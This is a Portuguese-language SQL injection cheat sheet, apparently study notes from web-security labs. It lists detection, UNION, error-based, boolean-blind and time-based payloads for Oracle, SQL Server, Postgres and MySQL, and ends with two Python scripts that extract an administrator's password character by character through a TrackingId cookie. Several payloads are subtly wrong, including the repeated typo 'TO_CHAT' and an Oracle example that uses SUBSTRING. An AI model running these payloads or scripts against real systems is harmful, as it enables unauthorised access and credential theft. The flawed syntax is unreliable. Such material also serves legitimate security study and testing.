# SQL Injection

## 1. Detecção básica

| Teste | Payload | Sinal |
|---|---|---|
| Single quote | `'` | Erro de sintaxe |
| Boolean true | `' OR 1=1--` | Resposta diferente |
| Boolean false | `' OR 1=2--` | Resposta normal
| Comentário | `--` (MySQL requer espaço) | -- |
| Comentário inline | `/* */` | -- |
| Comentário MySQL | `#` | -- |


## 2. Concatenação de string

| Banco | Sintaxe |
|---|---|
| Oracle, Postgres | `'foo'||'bar'` |
| SQL Server | `'foo'+'bar'` |
| MySQL | `'foo' 'bar'` ou `CONCAT('foo','bar')` |
| MySQL (nota) | `||` é OR por padrão; usar `CONCAT` |


## 3. Substring

| Banco | Sintaxe |
|---|---|
| Oracle | `SUBSTR('foobar', 4, 2)` |
| SQL Server | `SUBSTRING('foobar', 4, 2)` |
| Postgres | `SUBSTRING('foobar', 4, 2)` |
| MySQL | `SUBSTRING('foobar', 4, 2)` |


## 4. Comentários

| Banco | Sintaxe |
|---|---|
| Oracle, SQL Server, Postgres, MySQL | `-- comment` (MySQL requer espaço após `--`) |
| SQL Server, Postgres, MySQL | `/* comment */` |
| MySQL | `# comment` |


## 5. Versão do banco

| Banco | Query |
|---|---|
| Oracle | `SELECT banner FROM v$version` |
| Oracle | `SELECT version FROM v$instance` |
| SQL Server, MySQL | `SELECT @@version` |
| Postgres | `SELECT version()` |


## 6. Conteúdo do banco

**Listar tables**:

| Banco | Query |
|---|---|
| Oracle | `SELECT * FROM all_tables` (acessíveis ao usuário) |
| Oracle (todas) | `SELECT * FROM dba_tables` (requer privs) |
| SQL Server, Postgres, MySQL | `SELECT * FROM information_schema.tables` |
| SQL Server (alternativa) | `SELECT * FROM sys.tables` |
| Postgres (alternativa) | `SELECT * FROM pg_catalog.pg_tables` |
| SQLite | `SELECT * FROM sqlite_master` |

**Listar colunas**:

| Banco | Query |
|---|---|
| Oracle | `SELECT * FROM all_tab_columns WHERE table_name = 'TABLE'` |
| SQL Server, Postgres, MySQL | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE'` |


## 7. Error-based - Condition errors

| Banco | Payload | Erro esperado |
|---|---|---|
| SQL Server | `SELECT 'foo' WHERE 1 = (SELECT 'secret')` | `Conversion failed when converting the varchar value 'secret' to data type int` |
| Postgres | `SELECT CAST((SELECT password FROM users LIMIT 1) AS int)` | `invalid input syntax for integer: "secret"` |
| MySQL | `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))` | `XPATH syntax error: '\secret'` (MySQL 5.7; removido em 8.0) |
| MySQL (alternativa) | `UPDATEXML(1, CONCAT(0x7e, (SELECT 'secret')), 1)` | `XPATH syntax error` |
| Oracle | `SELECT CASE WHEN (1=2) THEN TO_CHAT(1/0) ELSE '' END FROM dual` | `ORA-01476: divisor is equal to zero` |


## 8. Determinando número de colunas

| Técnica | Payload | Nota |
|---|---|---|
| `ORDER BY` | `' ORDER BY 1--` (até quebrar) | MySQL: `--` com espaço |
| `UNION SELECT NULL` | `' UNION SELECT NULL, NULL, NULL--` | `NULL` aceita qualquer tipo |
| `UNION SELECT` com tipo | `' UNION SELECT NULL,'A',NULL--` | Testa qual coluna aceita string |
| Oracle | `' UNION SELECT NULL FROM DUAL--` | `FROM DUAL` obrigatório |
| Oracle (múltiplas) | `' UNION SELECT NULL, NULL FROM DUAL--` | -- |


## 9. Obtendo múltiplos valores em uma coluna

| Banco | Payload |
|---|---|
| Oracle/Postgres | `UNION SELECT username || ':' || password FROM users --` |
| MySQL | `UNION SELECT CONCAT(username,':',password) FROM users--` |
| SQL Server | `UNION SELECT username + ':' + password FROM users--` |


## 10. Blind SQL Injection - boolean-based

**Fluxo**:

1. Confirmar injeção `' AND 1=1--`  (true) vs `' AND 1=2` (false)

2. Determinar comprimento: `' AND LENGTH(password)>1--`

3. Extrair caractere por caractere: `' AND SUBSTRING(password,1,1)='a'--`

4. Binary search: `' AND SUBSTRING(password,1,1)>'m'--` (reduz tentativas)


**Exemplo (Oracle)**:

```text
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username = 'Administrator'),1,1) > 'm
```

**Exemplo (MySQL)**:

```text
xyz' AND (SELECT CASE WHEN (Username = 'Administrator' AND SUBSTRING(Password,1,1)>'m') THEN 1/0 ELSE 'a' END FROM Users)='a'
```


## 11. Blind SQL Injection - error-based

**Fluxo (Oracle)**:

1. Confirmar injeção: `trackingId=xyz'`

2. Fechar quote: `trackingId=xyz''` (erro desaparece)

3. Subquery válida: `trackingId=xyz'||(SELECT '')||'`

4. Subquery com `dual`: `trackingId=xyz'||(SELECT '' FROM dual)||'`

5. Tabela inexistente: `trackingId=xyz'||(SELECT '' FROM faketablexyz)||'` (erro)

6. Tabela existente: `trackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM=1)||'` (sem erro)

7. Condição falsa: `trackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAT(1/0) ELSE '' END FROM dual)||'` (sem erro)

8. Condição verdadeira: `trackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAT(1/0) ELSE '' END FROM dual)||'` (erro)

9. Testar usuário: `trackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAT(1/0) ELSE '' END FROM users WHERE username='administrator')||'`

10. Comprimento: `trackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`

11. Caractere: `trackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'`


**Nota**: `TO_CHAR(1/0)` é Oracle-specific. MySQL usa `1/0` (retorna NULL, não erro); Postgres usa `1/0` (erro de divisão por zero).


## 12. Error-based via verbose messages

**CAST**:

```sql
CAST((SELECT example_column FROM example_table) AS int)
```

**Erro esperado**: `ERROR: invalid input syntax for type integer "Example data"`

**Payload**:

```text
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)--
```

**Nota**: SQL Server usa `TOP 1` em vez de `LIMIT 1`.


## 13. Time-based

| Banco | Payload | Delay |
|---|---|---|
| SQL Server | `'; IF (1=2) WAITFOR DELAY '0:0:10'--` | 0s (false) |
| SQL Server | `'; IF (1=1) WAITFOR DELAY '0:0:10'--` | 10s (true) |
| MySQL | `' AND IF(1=1,SLEEP(10),0)--` | 10s |
| Postgres | `' AND (SELECT pg_sleep(10))--` | 10s |
| Oracle | `' AND (SELECT DBMS_LOCK.SLEEP(10) FROM dual)--` | 10s |

**Exemplo SQL Server**:

```text
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password,1,1)>'m')=1 WAITFOR DELAY '0:0:10'--
```


## 14. Python - blind boolean-based

```python
import requests
import string

i = 1
base_url = "https://..."
password = ''

while True:
    j = i
    for letter in string.ascii_letters + string.digits:
        blind_payload = f"' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),{i},1)='{letter}'--"
        cookies = {
            "TrackingId": f"VO4l8PS74TwR3beb{blind_payload}",
            "session": "..."
        }
        response = requests.get(base_url, cookies=cookies)
        if "Welcome" in response.text:
            print(letter, end="")
            i += 1
            break
    if j == i:
        break
```

**Nota**: não precisa usar o `+` com `requests` e `cookies=`.


## 15. Python - blind error-based (Oracle)

```python
import requests
import string

i = 1
base_url = "https://..."
password = ''

while True:
    j = i
    for letter in string.ascii_letters + string.digits:
        blind_payload = f"'||(SELECT CASE WHEN SUBSTR(password,{i},1)='{letter}' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'"
        cookies = {
            "TrackingId": f"SUmg6CAcn5VdUu8Y{blind_payload}",
            "session": "..."
        }
        response = requests.get(base_url, cookies=cookies)
        if "Internal" in response.text:
            print(letter, end="")
            i += 1
            break
    if j == i:
        break
```